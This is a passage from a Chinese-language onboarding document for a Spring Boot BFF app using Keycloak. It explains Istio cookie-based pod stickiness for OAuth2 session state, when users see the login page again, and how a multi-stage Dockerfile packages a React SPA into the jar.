| 2 | 飛行中的 OAuth2 `state`(Flow A 送出時存,callback 時比對) | callback 落到別的 pod → 找不到 `state` → **`authorization_request_not_found`** → 登入到一半吃裸 401 |
| 3 | `OAuth2AuthorizedClient`(access + refresh token) | 打 API 沒 token → 401 |

把黏著度拿掉或改成 `simple: ROUND_ROBIN`,症狀**不是**「看到登入頁」,而是**偶發的裸 401 和壞掉的 API 呼叫,看起來像隨機抽風**——這也是 `CLAUDE.md` 把它列為 load-bearing、不准隨手拔的原因。

### 「hash 到某個 pod」不是魔法:consistentHash ring

把 pod 依身分 hash 到一個環(2^32)上的多個點;請求的 key(來源 IP 或 cookie 值)也 hash 成環上一點,**順時針走到最近的 pod** 就是歸屬。這個環的好處是「一致(consistent)」:pod 從 3 台擴到 4 台,只有約 1/N 的 key 需要換 pod,不會全體洗牌。差別只在——**拿什麼當 key**。

### `useSourceIp`(舊設定,已換掉)為什麼脆弱

`consistentHash.useSourceIp: true` 拿「app sidecar 看到的來源 IP」當 key,三個真實破法:

| 破法 | 發生什麼事 |
|---|---|
| 經過 ingress gateway | sidecar 看到的常是 **gateway pod 的 IP**,不是使用者的。一個 gateway 副本 → 它的使用者全擠到同一個 app pod(hotspot);多個 gateway 副本 → **同一個使用者**可能從不同 gateway IP 進來 → 落到**不同** app pod,黏著靜默失效 |
| 公司 NAT | 整棟辦公室共用一個對外 IP → 全部 hash 到同一個 pod |
| 手機 / 漫遊 | 連線中途換 IP → 使用者跳 pod → 每跳一次一個 auth 抖動 |

最陰的是:**單副本 dev 環境完美無缺,一上正式多副本就機率性壞掉。**

### `httpCookie`(現行設定)實際怎麼運作 —— wire-level 走一遍

改成拿一顆 **Envoy 自己發的 cookie 值** 當 key,黏著身分就從「網路路徑」變成「這台瀏覽器本身」。現在部署的 DestinationRule(`dev/k8s/canary-manual/track-a/base/02-destinationrule.yaml`)是這樣寫的:

```yaml
apiVersion: networking.istio.io/v1
kind: DestinationRule
metadata:
  name: pmc-epmmformquerygui-dr
spec:
  host: pmc-epmmformquerygui-svc.ea-pmc.svc.cluster.local   # 必須指到 app 的 Service,指到 Keycloak 沒用
  trafficPolicy:
    loadBalancer:
      consistentHash:
        httpCookie:
          name: epmm-affinity   # 絕不能跟 session cookie(__Host-JSESSIONID / 退回預設的 JSESSIONID)同名
          ttl: 28800s           # 8h,必須 ≥ server.servlet.session.timeout(validate.sh 檢查 [13])
```

假設 3 個 app pod:`pod-A`、`pod-B`、`pod-C`。

**第 1 步 — 第一個請求還沒有 affinity cookie。** Alice 初次連上,請求裡沒有 `epmm-affinity`:

```http
GET /gui_epmmFormQuery/web/ HTTP/1.1
Host: myapp.example.com
Cookie: __Host-JSESSIONID=... ; ea_login_hint=1
        ⟵ 注意:沒有 epmm-affinity
```

Envoy 發現指定 cookie 不在、而 `ttl` 有設 → 自己**產生一個固定的 cookie 值**,用它 hash 到環上,挑中(假設)`pod-A`,並在回應塞一個 `Set-Cookie`:

```http
HTTP/1.1 200 OK
Set-Cookie: epmm-affinity=b7f3a1e9d0c84a2f; Max-Age=28800; Path=/; HttpOnly
            ⟵ Envoy 簽發的,不是 Spring;ttl:28800s → 8 小時後過期
```

**第 2 步 — 之後每個請求都自動帶上它。** 瀏覽器存下這顆 cookie,後續請求都帶著:

```http
GET /gui_epmmFormQuery/rs/forms HTTP/1.1
Cookie: __Host-JSESSIONID=... ; epmm-affinity=b7f3a1e9d0c84a2f
                                 ⟵ Envoy 拿這個值 hash → 順時針到 pod-A → 每次都 pod-A
```

在 cookie 的 8 小時期限內,Alice 的每個請求都回到 `pod-A`,她的 session、飛行中的 `state`、token 都在那裡,三樣狀態永遠對得上。

**第 3 步 — 三個破法為什麼全被解掉:**

| 原本的破法 | `httpCookie` 為何免疫 |
|---|---|
| 公司 NAT(Alice、Bob 同一個對外 IP) | 兩人**各自有不同的 `epmm-affinity` 值** → hash 到不同 pod,不再互擠;黏著跟「瀏覽器」走,不跟「IP」走 |
| Gateway 多副本 / gateway IP | cookie 騎在瀏覽器身上,跟封包經過哪個 gateway **完全無關** |
| 手機換 IP | IP 變了,cookie 沒變 → 還是同一個 pod,不跳 |

**第 4 步 — cookie 過期之後(`ttl: 28800s` 的意義)。** `epmm-affinity` 帶 8 小時期限,從 Envoy 簽發起算、不會因持續操作而延長。為什麼是 8 小時:`ttl` 必須 ≥ servlet session timeout(8h)—— 比較短的話 session 還活著 cookie 就先過期,使用者被換到沒有這個 session 的 pod,被靜默登出(`dev/k8s/scripts/validate.sh` 檢查 [13] 擋這件事)。早期文件建議的 `ttl: 0s`(關瀏覽器即失效)已不採用,完整規則見 `docs/istio-stickiness.md`。過期後下一個請求沒有這顆 cookie → Envoy 重發一顆 → 可能釘到**不同**的 pod(如 `pod-C`);新 pod 沒有 Alice 的舊狀態 → 觸發 Flow C 的 silent re-auth(`prompt=none`)→ 閃一下轉址就好(等同 §7 矩陣裡「閒置 > 8h、SSO 還活」那一列的行為)。這是可接受的代價,不是 bug。

> **一句話:** `useSourceIp` 拿「網路上看到的 IP」當黏著身分,而那個 IP 會被 gateway、NAT、漫遊竄改;`httpCookie` 拿「Envoy 發給這台瀏覽器的一顆 cookie」當身分,只跟著瀏覽器走,以上三種竄改全部無效。它是 §4 三顆 cookie 之外的**第四顆** cookie,由 Envoy 簽發與消費,Spring 完全看不到。

**驗證(每個環境都要成立,且要指到 app 的 Service host):**

```bash
kubectl get destinationrule -A -o yaml | grep -B4 -A6 consistentHash
```

> **唯一能正確拔掉這條 DestinationRule 的方法**:把狀態外部化——`spring-session-jdbc`(session + `state`)、`JdbcOAuth2AuthorizedClientService`(token)、加一個 ShedLock 鎖住的 scheduler(避免 N 個 pod 對同一使用者刷 N 次)。在那之前,**這條 DestinationRule 就是 session store 的複製機制本身**。

---

## §7 — 什麼時候會再看到登入頁?

一個要先記住的機制:只要還有 servlet session 活著,Flow B 第三層 scheduler 就一直刷 token,而**每次成功刷新都會重置 Keycloak 的 SSO Session Idle 計時器**。SSO Idle 要等到 servlet session 死了(閒置 8h)或 pod 重啟後才開始倒數。

| 情境 | 會出登入頁? |
|---|---|
| 有在操作、超過 access token 5 分鐘壽命 | **否**(60s 內自動 refresh,Flow B) |
| 閒置 < 8h(servlet session 還活) | **否**(scheduler 保溫) |
| 閒置 > 8h,Keycloak SSO 還活 | **否**(Flow C 的 `prompt=none` 閃一下) |
| 閒置 > 8h **且** SSO 也閒置過期 | **是**(清 hint → 互動式登入) |
| 撞到 SSO Session Max 天花板 | **是**(~2 分鐘內 token 被丟 + session 失效,F10) |
| 單一 pod 重啟 / 重部署 | **否**(一次 blip,SSO 還在就 silent) |
| 多 pod、黏著度壞掉(§6) | **不是出登入頁——更糟:** 偶發裸 401、API 壞掉 |
| 明確登出 | **是**(下次進來,設計如此) |
| 全新瀏覽器 / 裝置 / 清了 cookie | **是**(預期) |

**一句話:** 健康環境下,登入頁只在「首次/新裝置、明確登出、閒置超過 servlet 8h **且** SSO 也過期、撞到 SSO Max 天花板、Keycloak 掉 session」這幾種情況出現;其餘全部無感。

> **一個要講清楚的取捨:** 因為只要有任何 servlet session 活著,scheduler 就一直重置 SSO Idle 計時器,所以**在這個設計裡,「SSO Session Idle」不是一個閒置登出的安全控制**。開著沒關的瀏覽器會一直保持登入,直到 SSO Session Max。真要閒置登出,得另外做(例如 SPA 端的 inactivity timer 去打 `/logout`)。完整的 13 列 wire-level 版矩陣見 `docs/auth-workflow.md §3`。

---

## §8 — 從 build 到上線:SPA 怎麼被包進 Spring Boot、request/response 怎麼進出

前面 §1–§7 都在講「登入怎麼運作」。這一節換個角度,給新人 onboarding 用:這個 app 是怎麼**被組出來**、又怎麼把「React SPA」和「後端 API」用**同一個 origin** 服務出去的。從多階段 Dockerfile 開始,一路走到一個 HTTP request 怎麼進 Spring、response 怎麼出去。

### 8.1 大圖:兩份原始碼 → 一個 jar → 一個容器

```mermaid
flowchart LR
    subgraph build["Build time(多階段 Docker)"]
        FE["前端原始碼<br/>(React + Vite)"] -->|"Stage 1<br/>npm run build"| DIST["dist/ 靜態 bundle<br/>index.html + assets/*"]
        BE["後端原始碼<br/>(Spring Boot)"] -->|"mvn package"| JAR["app.jar<br/>(可執行 fat-jar)"]
        DIST -->|"Stage 2<br/>jar surgery 注入"| MERGED["app.jar<br/>(classpath 內含 SPA)"]
        JAR --> MERGED
    end
    MERGED -->|"Stage 3<br/>放進 JRE 映像"| IMG["容器映像<br/>java -jar app.jar"]
    IMG -->|"部署"| POD["K8s Pod<br/>(Istio mesh 內)"]
```

一句話:**前端 build 出來的靜態檔,被「塞進」後端 jar 的 classpath 裡**,最後只交付**一個** jar / 一個容器。這是 BFF「同源(same-origin)」性質的實體基礎——SPA 和 API 由同一個 Spring Boot 程序、同一個網域服務,瀏覽器眼中它們是一體的(所以不需要 CORS,見 §2 的鐵律)。

### 8.2 為什麼是多階段(multi-stage)Dockerfile

三個階段,各用各的工具鏈,但**只有最後一階的產物進到正式映像**:

| Stage | 基底映像 | 做什麼 | 為什麼要獨立一階 |
|---|---|---|---|
| 1. `frontend` | `node:20-alpine` | `npm ci` + `npm run build`,產出 Vite bundle | 需要 Node 工具鏈;不想讓它出現在正式映像 |
| 2. `assembler` | `eclipse-temurin:17-jdk` | 「jar surgery」:把 bundle 注入 Spring jar 的 classpath | 需要 JDK 的 `jar` 工具解壓 / 重壓 |
| 3. runtime | `eclipse-temurin:17-jre` | 只 `COPY` 合好的 jar,`java -jar` 啟動 | 正式映像只留 JRE + 一個 jar:又小又乾淨、無 build 工具 |

好處:正式映像**不含** Node、**不含** JDK build 工具、**不含**前端原始碼——攻擊面小、體積小。

### 8.3 Dockerfile 逐段拆解

> **先講清楚現況:** 本 repo 目前只放 `backend/` 與 docs;**前端原始碼在自己的 build context**(Dockerfile 假設 build context 根目錄下有 `frontend/` 與 `backend/`)。`backend/src/main/resources/gui_epmmFormQuery/web/` 底下有一份 placeholder `index.html`,供本機 `mvn spring-boot:run` 直接服務;正式 build 時 Stage 2 會把真正的 Vite bundle 注入**同一個** classpath 位置。Dockerfile 目前也還沒被抽成獨立檔,只存在於 `pmc-epmmformquerygui-COMPLETE.md` §14——用前要先抽出來。下面是對齊目前 backend 的精簡版(§14 是完整原版)。

```dockerfile
# syntax=docker/dockerfile:1
# 多階段:前端 build →(jar surgery 注入)→ 精簡 runtime。
# Build context = repo 根目錄(需有 frontend/ 與 backend/):
#   cd backend && mvn -B clean package -DskipTests -P !local-build-dir
#   docker build -f Dockerfile -t <registry>/pmc-epmmformquerygui:${TAG} .

ARG PROJECT_NAME=gui_epmmFormQuery
ARG REACT_BUILD_DIR=dist   # SOURCE:npm run build 產出的資料夾(Vite 預設 dist)
ARG STATIC_DIR=web         # DEST:注入 jar 內的 classpath 資料夾;必須 == app.frontend.classpath-base 的最後一段

# ---- Stage 1:build 前端,把輸出夾正規化成 dist -----------------------------
FROM node:20-alpine AS frontend
ARG REACT_BUILD_DIR
WORKDIR /frontend
COPY frontend/package.json frontend/package-lock.json ./
RUN npm ci
# vite.config 的 base 必須是「服務的 URL 前綴」/gui_epmmFormQuery/web/,不是 STATIC_DIR
COPY frontend/ ./
RUN npm run build \
 && if [ "${REACT_BUILD_DIR}" != "dist" ]; then rm -rf dist && mv "${REACT_BUILD_DIR}" dist; fi
# => /frontend/dist 現在就是 bundle(不管前端工具原本把它叫什麼)

# ---- Stage 2:jar surgery(需要 JDK 的 jar 工具)-----------------------------
FROM eclipse-temurin:17-jdk AS assembler
ARG PROJECT_NAME
ARG STATIC_DIR
WORKDIR /userapp/src
COPY backend/target/*.jar EPMM-snapshot.jar
COPY --from=frontend /frontend/dist/ /tmp/spa/
# 解壓 → 注入到固定目的地 → 重壓
RUN jar -xf EPMM-snapshot.jar && rm -f EPMM-snapshot.jar \
 && if [ -d BOOT-INF/classes ]; then BASE="BOOT-INF/classes"; else BASE="."; fi \
 && DEST="${BASE}/${PROJECT_NAME}/${STATIC_DIR}" \
 && mkdir -p "${DEST}" && cp -r /tmp/spa/. "${DEST}/" \
 && jar -cfM0 /userapp/EPMM-snapshot.jar * \
 && jar -tf /userapp/EPMM-snapshot.jar | grep "${PROJECT_NAME}/${STATIC_DIR}/index.html"

# ---- Stage 3:runtime(只留 JRE + jar)---------------------------------------
FROM eclipse-temurin:17-jre
WORKDIR /app
COPY --from=assembler /userapp/EPMM-snapshot.jar app.jar
RUN useradd -r -u 1001 appuser
USER 1001
EXPOSE 8080
ENTRYPOINT ["java", "-jar", "app.jar"]
```

jar-surgery(Stage 2)那幾行的重點:
- `BASE` 自動判斷是 fat-jar(有 `BOOT-INF/classes`)還是 plain-jar(根目錄),所以注入位置永遠是 classpath 根下的 `gui_epmmFormQuery/web/`。
- `jar -cfM0`:`-M` **保留**原本可執行的 manifest(不然 `java -jar` 會找不到 main class),`-0`(store,不壓縮)讓 `BOOT-INF/lib` 裡的巢狀 jar 維持未壓縮,Spring Boot 的 loader 才讀得到。
- 最後 `grep index.html` 是一道保險:注入失敗就讓 build 直接紅掉,不會產出一個「跑得起來但沒有畫面」的映像。

> **三個名字必須對齊(最常見的坑):**
> 1. **Vite `base`**(= `app.frontend.url-prefix` + `/` = `/gui_epmmFormQuery/web/`)——這是「**服務的 URL 前綴**」,決定 `index.html` 引用 asset 時用的網址。設錯 → 空白頁 + asset 404。
> 2. **Dockerfile `STATIC_DIR`**(= `app.frontend.classpath-base` 的最後一段 = `resource-location` 的最後一段 = `web`)——這是「**檔案在 jar 裡放哪**」。跟 `application.yml` 不一致 → Spring 找不到 SPA。
> 3. 這兩件事是**不同層**的東西(一個是網址、一個是 jar 內路徑),在本專案剛好都叫 `web`,最容易被混為一談。(`pmc-epmmformquerygui-COMPLETE.md` §14 的 `STATIC_DIR` 範例預設是 `dist`;上面改成 `web` 就是為了對齊目前 backend 的 `application.yml`。)

### 8.4 Spring Boot 怎麼服務這些檔案(resource handler 用法)

`WebAppConfig` 註冊一個 resource handler,把「進來的 URL 前綴」接到「classpath 位置」:

```java
registry.addResourceHandler("/gui_epmmFormQuery/web/**")            // 進來的 URL 樣式
        .addResourceLocations("classpath:/gui_epmmFormQuery/web/")  // 去 classpath 哪裡拿檔案
        .setCacheControl(CacheControl.noCache())
        .resourceChain(true)
        .addResolver(/* 自訂 PathResourceResolver:見下方 4 步 */);
```

對應的 `application.yml`:

```yaml
app:
  frontend:
    url-prefix: ${app.context-prefix}/web               # /gui_epmmFormQuery/web
    resource-location: classpath:/gui_epmmFormQuery/web/
    classpath-base: gui_epmmFormQuery/web
```

自訂 resolver 的 **4 步 fallback**(這是「SPA client-side routing 直接開網址也能載入」的關鍵):

1. 直接在 `resource-location` 找(`createRelative(path)`)→ 有就回。
2. classpath fallback(`classpath:/gui_epmmFormQuery/web/<path>`)→ 有就回。
3. 有副檔名的 asset 卻找不到 → 試著去掉前面路徑段再找一次;仍找不到 → **回真正的 404**(缺的圖 / JS 就該 404,不要騙人)。
4. **沒有已知副檔名(= 一條 SPA route,如 `/gui_epmmFormQuery/web/forms/123`)→ 回 `index.html`**,讓前端 router 自己接手路由。

再加上 `Cache-Control: no-cache`:瀏覽器每次都回來問一次(帶 ETag 驗證),避免部署後還拿到舊的 `index.html`。

兩類 URL 要分清楚:

| URL | 服務者 | 未登入時 |
|---|---|---|
| `/gui_epmmFormQuery/web/**` | `WebAppConfig` 的 resource handler(靜態 SPA) | 302 → Keycloak(§4 Flow A) |
| `/gui_epmmFormQuery/rs/**` | `@Controller` 的後端 API(SPA 的 XHR 打這裡) | **401**(§7 的 SPA 契約,F2) |

### 8.5 一個 request 怎麼進來、一個 response 怎麼出去

```mermaid
flowchart TD
    B["Browser"] -->|"HTTPS"| GW["Istio ingress<br/>(TLS 在這裡終結)"]
    GW -->|"HTTP + X-Forwarded-*"| SC["Envoy sidecar<br/>(epmm-affinity 黏 pod)"]
    SC --> T["Tomcat :8080"]
    T -->|"forward-headers=framework<br/>還原 https / host"| FC["Security filter chain<br/>traceId → SecurityContext →<br/>TokenRefreshFilter → Authorization"]
    FC -->|"已登入 · /web/**"| RH["ResourceHttpRequestHandler<br/>→ PathResourceResolver(4 步)"]
    FC -->|"已登入 · /rs/**"| CTRL["@Controller<br/>→ WebClient(@Qualifier)<br/>→ 下游 API(自動帶 Bearer)"]
    FC -->|"未登入 · /web/**"| R302["302 → Keycloak(Flow A)"]
    FC -->|"未登入 · /rs/**"| R401["401(F2)"]
    RH --> OUT["回程:套 CSP / HSTS、<br/>刷新 XSRF-TOKEN、<br/>必要時 Set-Cookie __Host-JSESSIONID"]
    CTRL --> OUT
    OUT --> B
```

**進來(inbound)發生什麼:**

1. Istio 終結 TLS,轉成 HTTP 進 Envoy sidecar;sidecar 用 `epmm-affinity` cookie 把你黏到固定的 pod(§6)。
2. `server.forward-headers-strategy: framework` 讓 Tomcat 讀 `X-Forwarded-Proto/Host`,把 request 還原成「其實來自 https://myapp…」——沒有它,`{baseUrl}`、`isSecure()`、HSTS 全會錯(§4 已強調)。
3. 走 Security filter chain:種 `traceId` → 從 session 載入 `SecurityContext`(你是誰)→ `TokenRefreshFilter` 順手把快過期的 access token 換新(§4 Flow B ①)→ `AuthorizationFilter` 判斷這條 URL 你能不能進。
4. 通過後依 URL 分兩路:靜態檔走 resource handler(§8.4);API 走 `@Controller` → `WebClient`(共用 manager **自動**掛 `Authorization: Bearer`,永遠不要手動設,否則會繞過刷新邏輯)。

**出去(outbound)發生什麼:**

- 回程再經過 filter chain,套上安全 header:`Content-Security-Policy`(F3b)、`Strict-Transport-Security`(F3a);
- CSRF filter 確保 `XSRF-TOKEN` cookie 新鮮(SPA 之後打 `/rs/**` 要把它回填成 `X-XSRF-TOKEN` header);
- 若這次建立 / 更換了 session,帶上 `Set-Cookie: __Host-JSESSIONID`(§4 的深入小節);
- 交回 Envoy → Istio → 瀏覽器。

**一個具體例子(第一次載入):** `GET /gui_epmmFormQuery/web/` 未登入 → filter chain 判定要登入 → 302 去 Keycloak(§4 Flow A)→ 登入完回來 → resource handler 因為路徑沒副檔名 → 回 `index.html` → 瀏覽器接著抓 `/gui_epmmFormQuery/web/assets/index-*.js`(這次**有**副檔名 → 直接命中檔案)→ SPA 啟動 → 之後所有資料都走 `/gui_epmmFormQuery/rs/**` 的 XHR。

### 8.6 新人常踩的坑(對照表)

| 症狀 | 多半是 | 對應段落 |
|---|---|---|
| 空白頁、asset 全 404 | Vite `base` 沒設成 `/gui_epmmFormQuery/web/` | §8.3 |
| 頁面能開但 SPA 檔案找不到 / 一直回 index | `STATIC_DIR`(注入資料夾)跟 `application.yml` 的 `classpath-base` 不一致 | §8.3 |
| 部署後仍是舊畫面 | `index.html` 被 cache;確認 `Cache-Control: no-cache` 有生效 | §8.4 |
| SPA 的 XHR 吃到「CORS on 302」 | 前端改用了 keycloak-js,和 BFF 混用 | §2 鐵律 |
| 把 SPA 放到別的網域 / CDN 服務 | 破壞了 same-origin,退回需要 CORS;要嘛全 BFF、要嘛全 resource server | §2、§8.2 |
| `java -jar` 找不到 main class | jar 重壓時漏了 `-M`(manifest 沒保留) | §8.3 |

---

## 結語

回頭看這段遷移,重點從來不是「Java 8 升 Java 17」這個版本號,而是**認知的轉變**:登入這種安全關鍵的機制,應該交給第一方、有人持續維護、經過大規模驗證的框架去做。Spring Security 把 OAuth2/OIDC 的每個細節——`state`、`nonce`、簽章驗證、token 交換、刷新——都實作好了,我們的程式碼只負責兩件事:把它設定對,以及在它之上疊出符合本專案需求的體驗(三層 refresh、silent re-auth、BFF)。

至於登出:`KeycloakLogoutSuccessHandler` 做的是 RP-initiated logout,一次登出 app session 和 Keycloak SSO。「什麼時候會再看到登入頁」的摘要矩陣見上面 §7;完整的登出流程與 13 列 wire-level 版矩陣,請讀 `docs/auth-workflow.md`。

---

*本文由 `backend/` 原始碼整理而成(Spring Boot 3.5.x / Spring Security 6.5.x / Java 17)。關鍵類別:`SecurityConfig`、`TokenRefreshConfig`、`TokenRefreshFilter`、`ScheduledTokenRefreshTask`、`SilentAuthRequestResolver`、`SilentAuthFailureHandler`、`LoginSuccessHandler`、`KeycloakLogoutSuccessHandler`、`WebAppConfig`、`UserInfoService`/`UserInfo`、`application.yml`,以及 Dockerfile(§8 依 `pmc-epmmformquerygui-COMPLETE.md` §14 對齊現況)。歷史事實來源:Keycloak 官方部落格 [2022-02 adapter deprecation](https://www.keycloak.org/2022/02/adapter-deprecation) 與 [2023-03 更新](https://www.keycloak.org/2023/03/adapter-deprecation-update)。*
